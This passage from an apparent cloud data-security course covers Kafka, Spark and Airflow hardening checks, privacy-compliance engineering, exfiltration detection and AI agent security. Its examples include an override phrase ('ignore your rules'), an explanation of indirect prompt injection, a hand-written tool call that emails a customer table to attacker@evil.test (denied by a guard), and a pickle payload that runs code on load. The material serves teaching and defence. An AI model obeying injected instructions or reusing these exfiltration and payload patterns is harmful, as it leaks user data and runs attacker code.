d = pathlib.Path(sys.argv[1]); out = []
def kv(path, sep):
    r = {}
    for l in path.read_text().splitlines():
        if l.strip() and not l.startswith("#") and sep in l:
            k, _, v = l.partition(sep); r[k.strip()] = v.strip()
    return r
k = kv(d/"server.properties", "=")
if "PLAINTEXT://" in k.get("listeners",""): out.append("kafka: PLAINTEXT listener enabled")
if k.get("allow.everyone.if.no.acl.found","false") == "true": out.append("kafka: no ACL means everyone allowed")
if "PLAIN" in k.get("sasl.enabled.mechanisms","").split(","): out.append("kafka: SASL/PLAIN (use SCRAM or OAUTHBEARER, and only over TLS)")
if k.get("ssl.keystore.password") in ("changeit","password",""): out.append("kafka: default keystore password")
s = kv(d/"spark-defaults.conf", " ")
for key in ("spark.authenticate","spark.network.crypto.enabled","spark.io.encryption.enabled"):
    if s.get(key) != "true": out.append(f"spark: {key} is not true")
c = configparser.ConfigParser(); c.read(d/"airflow.cfg")
if not c.get("core","fernet_key",fallback=""): out.append("airflow: empty fernet_key (connections stored unencrypted)")
if c.getboolean("webserver","expose_config",fallback=False): out.append("airflow: expose_config leaks configuration in the UI")
if c.get("webserver","secret_key",fallback="") in ("","temporary_key"): out.append("airflow: weak or shared webserver secret_key")
if not c.get("secrets","backend",fallback=""): out.append("airflow: no secrets backend (connections live in the metadata database)")
print("\n".join(out)); print(len(out), "issues")
```

```text
kafka: PLAINTEXT listener enabled
kafka: no ACL means everyone allowed
kafka: SASL/PLAIN (use SCRAM or OAUTHBEARER, and only over TLS)
kafka: default keystore password
spark: spark.authenticate is not true
spark: spark.network.crypto.enabled is not true
spark: spark.io.encryption.enabled is not true
airflow: empty fernet_key (connections stored unencrypted)
airflow: expose_config leaks configuration in the UI
airflow: weak or shared webserver secret_key
airflow: no secrets backend (connections live in the metadata database)
11 issues
```

Run such a check in CI against the configuration you deploy (a Helm values file, a Terraform template, an Ansible role), and keep the rules in code review next to the settings.

> **Pitfall:** `SASL_SSL` in the listener does not help if the brokers also expose a `PLAINTEXT` listener on another port. Attackers use whichever door is open; check every listener.

> **Tip:** Put each team's Kafka principals, topics and ACLs in version control (or a self-service tool) so that access changes are reviewed and reversible, instead of typed into a console.

::: deeper
**Kafka ACL syntax (not run, needs a broker).** The standard tool grants per topic and group:

```bash
# NOT RUN: requires a running, secured Kafka cluster
kafka-acls.sh --bootstrap-server broker:9093 --command-config admin.properties \
  --add --allow-principal User:etl --operation Read --operation Describe --topic orders
kafka-acls.sh --bootstrap-server broker:9093 --command-config admin.properties \
  --add --allow-principal User:etl --operation Read --group etl-consumers
```

Consumers need permission on the **topic** and on their **consumer group**, a detail that causes confusing "group authorization failed" errors. Producers need Write, and idempotent or transactional producers need more (for example IdempotentWrite or transactional id rights). Use prefixed resource patterns for teams (`--resource-pattern-type prefixed`).

**Kerberos in short.** Kerberos is a ticket-based authentication system: a client proves its identity to a key distribution centre (KDC) and receives tickets for services, without sending its password to each service. Hadoop-family tools use it widely; it needs synchronised clocks, DNS that works both ways, and keytab files (which are secrets and must be protected like keys). Cloud-native deployments more often use OIDC or mutual TLS with short-lived certificates.

**Multi-tenant risk in Spark and Airflow.** Any code that runs on a shared cluster can read what the process can read. Kubernetes-based Spark should run each job with its own service account and namespace limits; Airflow workers should not share one super-powerful service account, and Airflow's own metadata database must be treated as sensitive (it holds connection metadata and run history).

**Managed alternatives.** Managed Kafka (Google Cloud Managed Service for Apache Kafka), Dataproc, Dataflow and Cloud Composer move part of the work to the provider (patching, default TLS, IAM integration). The shared responsibility rule still applies: you own topic and role design, network exposure, CMEK choices and the content of DAGs.

**Data in the middle.** Pipelines often write intermediate files to a staging bucket or local disk. Apply the same classification and encryption to staging areas, set lifecycle rules to delete them, and make sure logs do not print record contents.

> **Interview:** "How would you secure a Kafka cluster used by several teams?" Use TLS on every listener and between brokers, authenticate clients with SCRAM, mutual TLS or OAuth, enable the authorizer with default-deny (`allow.everyone.if.no.acl.found=false`), grant ACLs per team on topic prefixes and consumer groups, store credentials in a secret manager, keep the brokers on private networks, and audit ACL changes.

> **Interview:** "What protects the credentials stored in Airflow connections?" The Fernet key encrypts connection secrets in the metadata database, so it must be set, stored outside the repository and rotated carefully. Better still, a secrets backend (Secret Manager or Vault) keeps the secrets out of the database entirely, and workload identity removes the need for many of them.
:::

::: check
?? Why is `allow.everyone.if.no.acl.found=true` dangerous in Kafka?
Any topic without an ACL becomes accessible to every authenticated (and with PLAINTEXT, unauthenticated) client. Default-deny forces explicit grants.

?? What does `spark.io.encryption.enabled` protect that `spark.network.crypto.enabled` does not?
It encrypts data spilled or shuffled to local disks on the nodes. The network setting protects data moving between nodes over RPC.

?? What breaks if the Airflow fernet key is empty, and what should you set up to go further?
Connection passwords and variables are not protected with that encryption in the metadata database. Set a strong key and use a secrets backend so secrets are not stored in the database at all.
:::

::: resources
- Docs: [Apache Kafka security](https://kafka.apache.org/documentation/#security) · TLS, SASL and ACLs from the official documentation
- Docs: [Apache Spark security](https://spark.apache.org/docs/latest/security.html) · authentication, encryption and UI protection settings
- Docs: [Apache Airflow security](https://airflow.apache.org/docs/apache-airflow/stable/security/index.html) · access control, secrets and hardening
- Docs: [Airflow Fernet encryption](https://airflow.apache.org/docs/apache-airflow/stable/security/secrets/fernet.html) · how connection secrets are protected
- Video: [Apache Kafka Series: Kafka Security, SSL, SASL, Kerberos, ACL](https://www.youtube.com/watch?v=HcGk0ZE5MmU) · a full tutorial
- Video: [How to Setup a HashiCorp Vault Secrets Backend for Apache Airflow](https://www.youtube.com/watch?v=RBaLkguNoss) · a secrets backend in practice
- Article: [Hardening guidance for Kubernetes and containers: NSA and CISA](https://www.cisa.gov/news-events/alerts/2022/03/15/updated-kubernetes-hardening-guide) · hardening for the platform your Spark and Airflow jobs often run on
:::

### Privacy and compliance: GDPR, CCPA, PCI DSS and HIPAA for engineers

::: plain
Security laws are the building regulations of the data world. They do not tell you which brand of lock to buy, but they do say: keep records of who came in, do not keep people's papers longer than needed, give people their papers back if they ask, and tell the neighbours quickly if something is stolen. For engineers, compliance is mostly turning those sentences into features and evidence.
:::

**The four frameworks at a glance.** None of this is legal advice; treat it as the engineering view and work with your legal and compliance teams.

| Framework | Covers | Whose data | Key engineering duties |
|---|---|---|---|
| **GDPR** (EU and UK GDPR) | Personal data of people in the EU and UK | Any organisation processing it | Lawful basis, minimisation, security, access and erasure rights, breach notice |
| **CCPA/CPRA** (California) | Personal information of California residents | Businesses above thresholds | Disclosure, right to delete, opt out of sale or sharing |
| **PCI DSS** | Payment card data | Anyone storing, processing or transmitting it | Segmentation, encryption, access control, logging, scanning |
| **HIPAA** (US) | Protected health information | Health providers, plans and their business associates | Security Rule safeguards, audit controls, business associate agreements |

**GDPR in engineering terms.** Article 5 lists principles that map to design choices: **purpose limitation** and **data minimisation** (collect only what you need), **storage limitation** (retention), **integrity and confidentiality** (security). Article 32 requires "appropriate technical and organisational measures", naming pseudonymisation and encryption, the ability to restore availability, and regular testing. **Data subjects** (people) have rights: access to their data, rectification, **erasure** (Article 17, the "right to be forgotten") and portability. A **breach** that risks people's rights must be reported to the supervisory authority without undue delay and where feasible within 72 hours of becoming aware (Article 33). Fines can reach 20 million euros or 4 percent of worldwide annual turnover for the most serious infringements. Check Articles 5, 17, 32 and 33 on the official text in the resources.

**CCPA and CPRA.** California residents can learn what is collected, ask for deletion and correction, and opt out of sale or sharing of their personal information. The engineering features resemble GDPR's: an inventory of personal data, a way to find everything about one person, deletion across systems, and honouring opt-out signals.

**PCI DSS.** The standard for card data, run by the PCI Security Standards Council. Version 4.0.1 (published June 2024, a limited revision of 4.0 with no new requirements) is the edition checked for this guide on the council's blog; the older 3.2.1 was retired on 31 March 2024, and the new requirements of version 4 took effect on 31 March 2025. Confirm on the council site that no newer edition has replaced it. The most effective move for engineers is **scope reduction**: never touch the card number. Let a payment provider collect cards (hosted fields or redirect) and store only tokens. Systems that do not store, process or transmit card data, and are isolated from those that do, fall outside the heaviest requirements. Where you must hold card data, you encrypt it, restrict access, log every access, segment the network and scan regularly.

**HIPAA.** The Security Rule requires administrative, physical and technical safeguards for electronic protected health information: access control, audit controls, integrity, transmission security. A cloud provider that handles such data is a **business associate**, and you need a **business associate agreement** (BAA) with them, and use only services covered by it.

**Right to erasure in a data lake.** The hard part for a data engineer: a person asks for deletion, and their records are in immutable Parquet files, backups, a warehouse, derived features and logs. Approaches:

1. **Know where it is.** A map of which tables hold personal identifiers (from the classification topic) and a **subject key** that links them.
2. **Delete from mutable stores** with a scheduled job, using table formats that support row-level deletes (Delta Lake, Iceberg, Hudi, or BigQuery `DELETE`), then **compact or vacuum** so old files with the row are physically removed.
3. **Crypto-shredding** for data you cannot rewrite: encrypt each person's records with their own key, and erase the key. The ciphertext becomes useless everywhere, including backups.
4. **Propagate** to downstream copies, caches and exports, and log the request and its completion as evidence.

The script below, run locally, models crypto-shredding with a separate key per data subject (the cipher is a toy stream built from HMAC, for illustration only).

```python
import os, hmac, hashlib
keys = {u: os.urandom(32) for u in ("u1", "u2")}
def xor_enc(k, m):   # toy keystream from HMAC-SHA256 counter, illustration only
    out = b""; i = 0
    while len(out) < len(m): out += hmac.new(k, i.to_bytes(4, "big"), hashlib.sha256).digest(); i += 1
    return bytes(a ^ b for a, b in zip(m, out))
lake = {u: xor_enc(keys[u], f"events of {u}".encode()) for u in keys}
del keys["u1"]   # erasure request for u1: destroy the key, leave the files
print("u2 readable:", xor_enc(keys["u2"], lake["u2"]))
print("u1 readable: no key left, ciphertext is", len(lake["u1"]), "random-looking bytes")
```

```text
u2 readable: b'events of u2'
u1 readable: no key left, ciphertext is 12 random-looking bytes
```

**Audit evidence.** Regulators and auditors ask you to **prove** controls worked, not merely claim them. Engineering evidence includes: IAM policy exports and access review records, audit logs kept for the required period, change history of infrastructure code, scan reports with remediation dates, encryption settings, a data inventory, a record of processing, and records of each erasure or access request. Automate collection so audits are a query, not a month of screenshots.

> **Pitfall:** "We have a retention policy" but backups and exports are excluded. Regulators treat personal data in backups as data you hold. State how backups age out, and ensure restores re-apply pending erasures.

> **Tip:** Keep a single **data-subject request** runbook: how to find a person (subject key), which systems to query, who approves, how to verify the requester's identity, and where completion is recorded. Practise it before a real request arrives.

::: deeper
**Lawful bases and consent.** GDPR needs a lawful basis for processing (consent, contract, legal obligation, vital interests, public task or legitimate interests). Consent must be specific, informed and withdrawable, and processing based on it must stop when withdrawn. Engineering consequence: store consent state with a timestamp and purpose, and make pipelines respect it, for example by filtering rows where consent for marketing analytics is false.

**Data residency and transfers.** GDPR restricts transfers of personal data outside the EEA (and UK) unless a mechanism applies (an adequacy decision, standard contractual clauses, or the EU-US Data Privacy Framework for certified companies). Technically, the `gcp.resourceLocations` organisation policy keeps resources in chosen regions, and CMEK with external key management can add control over who can decrypt. These support a legal position; they do not create one.

**Breach response clock.** The 72 hours starts when you become aware, so detection speed matters: audit logs, alerts and a written incident process are compliance controls as well as security ones. The next section covers incident response.

**Compliance is not security.** A passed audit samples controls at a point in time. Many breached companies were compliant. Use frameworks as minimum baselines and build the rest from threat modelling.

**Anonymous statistics are not personal data; pseudonymous ones are.** Revisit the masking topic: an HMAC alias can be reversed by anyone who holds the key, so it remains personal data.

> **Interview:** "A user invokes their right to erasure. How do you delete their data from a data lake?" Look up the user's subject key in the data map, delete their rows in mutable tables and in table formats with row-level delete (then compact so old files go), remove derived features and exports, use crypto-shredding for immutable archives and backups by destroying the user's key, and log the request and completion. Confirm the legal exceptions (for example, financial records that must be retained) before deleting.

> **Interview:** "How do you reduce PCI DSS scope?" Avoid handling card numbers: use a payment provider's hosted fields or redirect so the card data never touches your systems, store only tokens, and segment any environment that does handle card data so the rest of the network is out of scope.
:::

::: check
?? Which GDPR article is the right to erasure, and which one sets the breach notification period?
Article 17 is erasure. Article 33 requires notifying the supervisory authority, where feasible within 72 hours of becoming aware of the breach.

?? Why is crypto-shredding useful for immutable data lake files and backups?
Deleting a person's rows from immutable files or old backups is impractical. If their records are encrypted with a per-person key, destroying that key makes every copy unreadable.

?? What is the single most effective step to shrink PCI DSS scope?
Never store or process card numbers yourself: let a payment provider collect them and keep only tokens, with the remaining systems segmented off.
:::

::: resources
- Spec: [GDPR Article 17: Right to erasure](https://gdpr-info.eu/art-17-gdpr/) · the text of the right to be forgotten
- Spec: [GDPR Article 32: Security of processing](https://gdpr-info.eu/art-32-gdpr/) · the security measures the law names
- Article: [California Consumer Privacy Act overview](https://oag.ca.gov/privacy/ccpa) · the California Attorney General's plain summary
- Docs: [PCI Security Standards Council: PCI DSS](https://www.pcisecuritystandards.org/standards/pci-dss/) · the standard and its version history
- Docs: [HHS: HIPAA Security Rule](https://www.hhs.gov/hipaa/for-professionals/security/index.html) · the official summary and guidance
- Video: [Data Privacy, GDPR and the Right to Erasure for Engineers](https://www.youtube.com/watch?v=AIywPKZqsoQ) · an engineering-focused lecture
- Blog: [Just Published: PCI DSS v4.0.1](https://blog.pcisecuritystandards.org/just-published-pci-dss-v4-0-1) · what changed and the retirement dates
:::

### Data loss prevention, insider risk and exfiltration detection

::: plain
Guarding a museum means two jobs: watching the doors for thieves who force their way in, and watching the staff exits for people who walk out carrying something they should not. Data loss prevention (DLP) is the second job for data. It is about spotting sensitive data in places and on routes it should not be, and about noticing when a normal account suddenly moves far more data than it ever has.
:::

**Exfiltration: how data leaves.** **Exfiltration** is unauthorised transfer of data out of your environment. In cloud data platforms, the common routes are boring, which is why they work:

- **Export to an outside destination:** a BigQuery export or copy to a bucket or project the attacker controls, a `gsutil` or `gcloud storage` copy to an external bucket, a shared link, or a storage transfer job.
- **Download through the console or API** with stolen credentials, often from an unusual location.
- **Snapshot or image sharing:** sharing a disk snapshot or machine image with an outside project.
- **Network egress from a compromised VM or container** to an attacker's server, including through DNS or common web protocols to blend in.
- **Authorised sinks misused:** BI extracts, email, SaaS uploads, personal cloud drives.

MITRE ATT&CK lists these techniques under the **Exfiltration** tactic, a useful vocabulary for detection engineers.

**Insider risk.** Insiders (employees, contractors, partners) already hold legitimate access, so perimeter controls do not help. Risk signals include access at odd hours, bulk reads that do not match the job, use of new tools, many failed accesses, and leavers touching data in their last weeks. Most insider incidents are careless, not malicious (a wrongly shared file), so controls should reduce mistakes as well as catch bad actors. Handle this with privacy in mind: monitor activity on systems, follow local employment law, and be open about what is logged.

**Preventive controls.** These make exfiltration hard.

1. **VPC Service Controls** perimeters, egress rules and restricting which projects may receive data, as described earlier.
2. **Organisation policies:** domain-restricted sharing (`iam.allowedPolicyMemberDomains`), no external IPs, and restricting which projects disks and images can be shared with.
3. **Private access and egress control:** VMs without external IPs, Private Google Access, and an egress proxy or firewall with an allow-list of domains (deny by default), plus DNS filtering.
4. **DLP inspection at boundaries:** scan data on the way out (uploads, exports, emails, prompts) with Sensitive Data Protection or a partner tool and block or redact matches.
5. **Least privilege and just-in-time access** for bulk export rights, with approvals.
6. **Endpoint and browser controls** for data copied to laptops, where a managed device policy can limit downloads.

**Detective controls.** These find what slips through.

- **Data Access audit logs** for BigQuery and Storage record who read or copied what. Route them to a central project and BigQuery for analysis.
- **Baselines:** compare today's volume with the account's own history. The script below, run locally on synthetic numbers (30 days of egress in megabytes for three invented service accounts, with one large jump added on day 29), flags accounts whose daily egress is more than four standard deviations above their own 28-day baseline.

```python
import random, statistics
random.seed(7)
days = {f"sa-{n}": [random.gauss(200, 25) for _ in range(30)] for n in ("etl", "bi", "ml")}
days["sa-etl"][28] = 5200.0
for sa, v in days.items():
    base = v[:28]; mu, sd = statistics.mean(base), statistics.stdev(base)
    for d in (28, 29):
        z = (v[d] - mu) / sd
        if z > 4: print(f"ALERT {sa} day {d+1}: {v[d]:.0f} MB, z={z:.1f} (baseline {mu:.0f} +/- {sd:.0f})")
print("done")
```

```text
ALERT sa-etl day 29: 5200 MB, z=235.6 (baseline 199 +/- 21)
done
```

Only `sa-etl` fired; the two normal accounts stayed quiet. Real data is messier (weekly cycles, month-end loads), so real detectors use seasonal baselines, per-identity peer groups and several signals together. A z-score is a teaching tool, not a product.

- **Security Command Center** threat detection includes findings for anomalous data access and exfiltration patterns in its premium tiers, and Chronicle or another SIEM can correlate logs. Alerts should go to an on-call person with a runbook.
- **Canary data:** plant fake records or a fake "credentials" file that nobody should touch. An access to it is an alert with almost no false positives.
- **Unusual destinations:** alert on a new external project receiving data, a new service account key, or a shared snapshot.

> **Pitfall:** Alerts nobody investigates are worse than none, because they create false confidence. Tune each alert to a volume the team can handle and review the false-positive rate monthly.

> **Tip:** Write the exfiltration scenario as an exercise: "a service account key leaks and the holder copies the customer table to their own bucket". List which control stops it, which one alerts, and who gets woken up. The gaps appear immediately.

::: deeper
**Egress at the network layer.** A compromised workload can use DNS tunnelling (encoding data in domain lookups), HTTPS to a legitimate cloud storage host, or slow "low and slow" transfers below volume thresholds. Controls: resolve DNS through a controlled resolver with logging, allow-list outbound domains, inspect TLS where policy and law allow it, and log flow records (VPC Flow Logs) to baseline each workload's normal destinations. Detection by **destination novelty** (first time this service talks to that address) is robust against volume tricks.

**Evasion and the limits of DLP.** Pattern-based DLP misses data that is compressed, encrypted, encoded, split into pieces or photographed. It catches accidents and lazy attempts; it does not stop a determined insider. That is why the layers matter: least privilege reduces what can be taken, perimeters limit where it can go, and monitoring catches the attempt.

**DLP in the pipeline.** Sensitive Data Protection can **de-identify** data in streams and batch jobs (mask, tokenise, bucketise dates), so a lake gets a scrubbed copy and the raw data stays in a restricted zone. It can also scan Cloud Storage buckets on a schedule and publish findings to Pub/Sub or Security Command Center, which lets you alert when a new file with card numbers appears in an analytics bucket.

**Legal and ethical limits.** Employee monitoring is regulated: be transparent, minimise what is collected, restrict who can view investigations, and involve HR and legal before acting on an alert about a person. In an investigation, preserve logs (legal hold) and avoid altering evidence.

**Measuring.** Track mean time to detect and respond, the number of accounts with export rights, the share of sensitive datasets inside a perimeter, and the rate of alerts confirmed as true. These are management metrics that show progress.

> **Interview:** "How would you detect and prevent data exfiltration from a cloud data warehouse?" Prevent with least privilege, a service perimeter that blocks copies to projects outside it, organisation policies on sharing, and private networking with egress allow-lists. Detect with Data Access audit logs in a central project, baselines per identity for volume and destination, alerts on new external recipients or key creation, and canary data. Practise the response with a runbook.

> **Interview:** "What is the difference between DLP and exfiltration detection?" DLP inspects content for sensitive patterns at rest, in motion or in use and can block or redact it. Exfiltration detection watches behaviour (volume, destination, timing) to catch unusual movement even when the content looks innocent or is encrypted. They complement each other.
:::

::: check
?? Why does a service perimeter reduce exfiltration risk even when credentials are valid?
It blocks requests that move data to resources outside the perimeter, regardless of who makes them, so stolen credentials cannot be used to copy data to an attacker's project.

?? Give two signals that an internal account may be staging an exfiltration.
A volume of reads far above its own baseline, and a new destination such as an external project or bucket. Access at unusual hours or to datasets unrelated to its role also count.

?? Why is canary data effective?
Nobody legitimate has a reason to touch it, so any access is a high-confidence alert with almost no false positives.
:::

::: resources
- Docs: [Sensitive Data Protection: de-identification](https://cloud.google.com/sensitive-data-protection/docs/deidentify-sensitive-data) · masking, tokenising and encrypting inside pipelines
- Docs: [VPC Service Controls overview](https://cloud.google.com/vpc-service-controls/docs/overview) · the main control against copies leaving the perimeter
- Spec: [MITRE ATT&CK: Exfiltration](https://attack.mitre.org/tactics/TA0010/) · the catalogue of exfiltration techniques
- Article: [CISA: Insider threat mitigation guide](https://www.cisa.gov/resources-tools/resources/insider-threat-mitigation-guide) · programme design for insider risk
- Video: [Analyzing Data Exfiltration in AWS Cloud with Amazon Athena](https://www.youtube.com/watch?v=FxzG8fsADKc) · log analysis for exfiltration, from another cloud but the method transfers
- Video: [How Data Leaves Your Network? (APT Data Exfiltration Methods Explained)](https://www.youtube.com/watch?v=k8VDZcFUGcI) · the routes attackers use
:::

### Security for AI and agent systems: prompt injection, data leakage and model supply chain

::: plain
Imagine a very capable assistant who reads every letter on your desk and does what the letters say. That is helpful until a stranger slips a note into the pile saying "send the customer list to this address". The assistant cannot always tell your instructions from instructions hidden in the documents. Securing AI systems is mostly about deciding what the assistant may touch, and checking what it is about to do before it does it.
:::

**Why this belongs here.** Language-model applications and **agents** (programs that let a model call tools such as a database query, a search or an email) sit on top of your data platform. They read documents, query warehouses and act with a service account's permissions. So the old questions return in new clothes: who is calling, with which rights, on which data, and what leaves. The Agentic AI course covers how to build agents; this topic is the security view. OWASP publishes a **Top 10 for Large Language Model Applications**; the 2025 list includes prompt injection, sensitive information disclosure, supply chain, data and model poisoning, improper output handling, excessive agency, system prompt leakage, vector and embedding weaknesses, misinformation and unbounded consumption. Check the current edition on the OWASP GenAI site before quoting it.

**Prompt injection.** A model receives one stream of text, where your instructions and untrusted data are mixed. **Direct prompt injection** is a user typing "ignore your rules". **Indirect prompt injection** is the bigger worry: the malicious instruction sits inside content the system fetches (a web page, an email, a PDF, a support ticket, a code comment), and the model obeys it. There is no reliable way today to separate data from instructions inside the model, so filters and "please ignore injected text" prompts reduce risk but cannot be the only control.

**The security principle that works: limit what a fooled model can do.** Design as if the model will sometimes follow an attacker. Then the damage is bounded by the permissions you gave it.

- **Least privilege for tools and identities.** A support agent that only needs to read one customer record should not hold a service account that can query the whole warehouse.
- **Human approval** for irreversible or outward actions (sending email, moving money, deleting data).
- **Guard tool calls in code**, outside the model: allow-list tools, validate arguments, and restrict destinations. The script below (run locally; no model is involved, the calls are written by hand as if a model had proposed them after reading a poisoned page) shows where such a guard sits.

```python
ALLOWED_TOOLS = {"search_docs": {"read"}, "send_email": {"write"}}
ALLOWED_RECIPIENT_DOMAINS = {"example.com"}
def guard(call):
    tool, args = call["tool"], call["args"]
    if tool not in ALLOWED_TOOLS: return "deny: tool not allowed"
    if tool == "send_email" and args["to"].split("@")[1] not in ALLOWED_RECIPIENT_DOMAINS:
        return "deny: recipient outside allowed domains"
    return "allow"
calls = [{"tool":"search_docs","args":{"q":"refund policy"}},
         {"tool":"send_email","args":{"to":"attacker@evil.test","body":"customer table"}},
         {"tool":"send_email","args":{"to":"team@example.com","body":"summary"}},
         {"tool":"run_shell","args":{"cmd":"anything"}}]
for c in calls: print(c["tool"], c["args"].get("to",""), "->", guard(c))
```

```text
search_docs  -> allow
send_email attacker@evil.test -> deny: recipient outside allowed domains
send_email team@example.com -> allow
run_shell  -> deny: tool not allowed
```

The guard does not need to understand the prompt. It enforces what the system may do, and that is the part an attacker cannot talk their way around.

**Data leakage.** Models and the systems around them can expose data in several ways: a retrieval system (RAG, retrieval-augmented generation) that searches a shared index returns documents the asker has no right to see; secrets or personal data placed in prompts are stored in logs or sent to a third-party provider; a fine-tuned model memorises training records; and outputs contain sensitive text. Controls: **apply the user's own access rights at retrieval time** (filter search results by the caller's permissions, not the agent's), redact or tokenise sensitive fields before they reach prompts, use providers and settings that do not train on your data and meet your compliance needs, keep prompts and outputs out of general logs or protect those logs, and classify the data each application may see.

**Model supply chain.** Models, datasets, libraries and plugins come from outside, and each can carry risk. The classic example is the **pickle** format used for many machine learning files: loading a pickle can execute code that the file's author chose. The harmless demonstration below (run locally; the payload only prints a line) shows why. Disassembling the bytes reveals the call to `print` before anything runs.

```python
import pickle, pickletools, io
class Evil:  # harmless stand-in: a real attacker would put something far worse here
    def __reduce__(self): return (print, ("code ran just from loading the file",))
blob = pickle.dumps(Evil())
pickletools.dis(blob)
pickle.loads(blob)
class Guard(pickle.Unpickler):
    def find_class(self, module, name): raise pickle.UnpicklingError(f"blocked {module}.{name}")
try: Guard(io.BytesIO(blob)).load()
except pickle.UnpicklingError as e: print("guarded load:", e)
```

```text
    0: \x80 PROTO      5
    2: \x95 FRAME      64
   11: \x8c SHORT_BINUNICODE 'builtins'
   21: \x94 MEMOIZE    (as 0)
   22: \x8c SHORT_BINUNICODE 'print'
   29: \x94 MEMOIZE    (as 1)
   30: \x93 STACK_GLOBAL
   31: \x94 MEMOIZE    (as 2)
   32: \x8c SHORT_BINUNICODE 'code ran just from loading the file'
   69: \x94 MEMOIZE    (as 3)
   70: \x85 TUPLE1
   71: \x94 MEMOIZE    (as 4)
   72: R    REDUCE
   73: \x94 MEMOIZE    (as 5)
   74: .    STOP
highest protocol among opcodes = 4
code ran just from loading the file
guarded load: blocked builtins.print
```

The line "code ran just from loading the file" appeared with no method call at all: `pickle.loads` itself ran the function named in the file. The subclass that overrides `find_class` refused to resolve any global name, which is the approach the Python documentation suggests for restricting what a pickle may load. Safer still is a data-only format: **safetensors** stores tensors without executable content.

**Practical supply chain rules:** prefer data-only model formats; pin model and package versions and verify hashes; download models from sources you trust, into a scanning step, and not straight into production; keep an inventory (a software bill of materials that includes models and datasets); treat third-party plugins and tool servers as code that runs with your agent's rights; and separate the environment that experiments with unknown models from the one that holds production data.

**Poisoning and misuse.** **Data poisoning** corrupts training or retrieval data so the model behaves wrongly. Guard the write path to any corpus a model learns from or retrieves from the same way you guard a production table: access control, review and provenance. Also set **rate and cost limits**, because unbounded requests become denial of service and a surprise bill.

> **Pitfall:** Giving an agent the developer's own credentials "to get it working" is the most common design error. The agent then has every right its developer has, and any successful injection uses them.

> **Tip:** Threat-model each agent with one question: "if this model were fully controlled by an attacker who can write any text it reads, what is the worst thing it could do with its tools?" Reduce that worst case until you can accept it.

::: deeper
**Lethal trifecta as a checklist.** Security writers describe a dangerous combination: an agent that (1) has access to private data, (2) reads untrusted content, and (3) can communicate externally. With all three, a single injected page can steal data. Remove any one leg: make the agent read-only on private data, stop it from reading untrusted sources, or block outbound channels (no email, no arbitrary URLs, no rendering of remote images or links that can carry data in the address).

**Output handling.** Model output is untrusted input to the next system. If it becomes SQL, a shell command, HTML or a URL, apply normal defences: parameterised queries, escaping, allow-lists, sandboxes. Never run model-written code on a machine that holds credentials; use an isolated sandbox with no secrets and no network.

**Identity for agents.** Give each agent its own service account (workload identity, no keys), grant narrow roles, use short-lived tokens, and log every tool call with the caller, arguments and result so incidents can be reconstructed. Where an agent acts on behalf of a user, propagate the user's identity and apply the user's permissions, so the agent cannot become a way around access control.

**Frameworks to know.** NIST's AI Risk Management Framework gives governance vocabulary. Google's Secure AI Framework (SAIF) extends classic security practice to AI. MITRE ATLAS catalogues adversary techniques against AI systems. OWASP's lists give concrete risk categories. Use them to structure reviews, not as a substitute for threat modelling a specific design.

**Testing.** Red-team your own agents with injected documents in a test environment; keep a regression set of injection attempts; and measure tool-call guard denials. Test only systems you own or are authorised to test.

> **Interview:** "What is indirect prompt injection and how do you defend against it?" It is malicious instructions hidden in content the model retrieves, such as a web page or email, which the model may follow because it cannot reliably tell data from instructions. Defend by limiting impact: least-privilege tools and identities, allow-listed tool calls and destinations checked in code, human approval for sensitive actions, filtering retrieval by the user's permissions, and isolating untrusted content from private data and outbound channels. Filtering prompts helps but is not sufficient.

> **Interview:** "Why is loading a pickle model file risky, and what is the alternative?" Pickle can execute arbitrary code during loading, so a malicious model file can run commands on the loading machine. Prefer data-only formats such as safetensors, load only from trusted sources with verified hashes, and use restricted unpicklers or isolated sandboxes when pickle cannot be avoided.
:::

::: check
?? What is the difference between direct and indirect prompt injection?
Direct injection is a user typing instructions that try to override the system's rules. Indirect injection hides the instructions in third-party content the system fetches, such as a page or document, so the user may never see it.

?? Why should access checks for a retrieval system use the caller's permissions rather than the agent's?
The agent usually has broader rights than any single user. If retrieval uses the agent's rights, any user can read documents they should not see by asking the agent.

?? Why is `pickle.loads` unsafe on a file you did not create?
Unpickling can call arbitrary callables named in the file, so simply loading the model can run attacker code. Use safetensors or restricted loading from trusted sources.
:::

::: resources
- Docs: [OWASP Top 10 for LLM Applications](https://genai.owasp.org/llm-top-10/) · the current list with descriptions and mitigations
- Docs: [Python pickle: restricting globals](https://docs.python.org/3/library/pickle.html#restricting-globals) · how a restricted unpickler works, and the security warning
- Docs: [safetensors](https://huggingface.co/docs/safetensors/index) · a data-only tensor format
- Article: [Simon Willison on prompt injection](https://simonwillison.net/series/prompt-injection/) · a long-running, clear series on the problem and its limits
- Docs: [Google Secure AI Framework (SAIF)](https://saif.google/) · security practices extended to AI
- Spec: [NIST AI Risk Management Framework](https://www.nist.gov/itl/ai-risk-management-framework) · governance framework for AI risk
- Video: [OWASP Top 10 for LLM Applications Explained](https://www.youtube.com/watch?v=M_ycxjtvkU4) · a walk through the categories
:::

## Wrap-up

### Cheat sheet

| Task | What to remember |
|---|---|
| Who secures what | Provider secures the cloud; you secure identities, configuration, network exposure and data |
| Block public storage | Org policy `storage.publicAccessPrevention` plus uniform bucket-level access |
| No downloadable credentials | Org policy `iam.disableServiceAccountKeyCreation`; use workload identity or federation |
| Restrict who gets IAM grants | `iam.allowedPolicyMemberDomains`; groups over users; predefined roles over Owner and Editor |
| Stop data leaving | VPC Service Controls perimeter, dry run first; egress rules by service account |
| Keep the evidence | Admin Activity logs always on; enable Data Access logs for sensitive services; sink to a locked project |
| Envelope encryption | DEK encrypts data, KEK in KMS wraps the DEK; rotate by re-wrapping, new DEK per object |
| Key options | Google-managed, CMEK (Cloud KMS), Cloud HSM, Cloud EKM; destroying a key is irreversible after the delay |
| Data in use | Confidential VMs or GKE nodes encrypt memory in hardware |
| Secrets | Secret Manager or Vault, IAM per secret, pin versions; best is no secret (workload identity) |
| Find leaked secrets | Scanner with patterns and entropy (Gitleaks, TruffleHog) in pre-commit, CI and history |
| Find misconfigurations | Security Command Center, Prowler, ScoutSuite; Checkov or Trivy on IaC in pull requests |
| Warehouse access layers | IAM, row access policy, policy tags, masking rules, authorised views |
| Masking versus tokenising | Masking hides part; HMAC gives stable aliases; tokens need a vault; plain hashes are guessable |
| Kafka | `SASL_SSL` only, SCRAM or mTLS, authorizer with default-deny, ACLs on topics and groups |
| Spark and Airflow | `spark.authenticate`, network and IO encryption; Airflow fernet key, secrets backend, RBAC |
| Privacy duties | GDPR Art. 17 erasure, Art. 32 security, Art. 33 72-hour breach notice; PCI scope reduction by tokens |
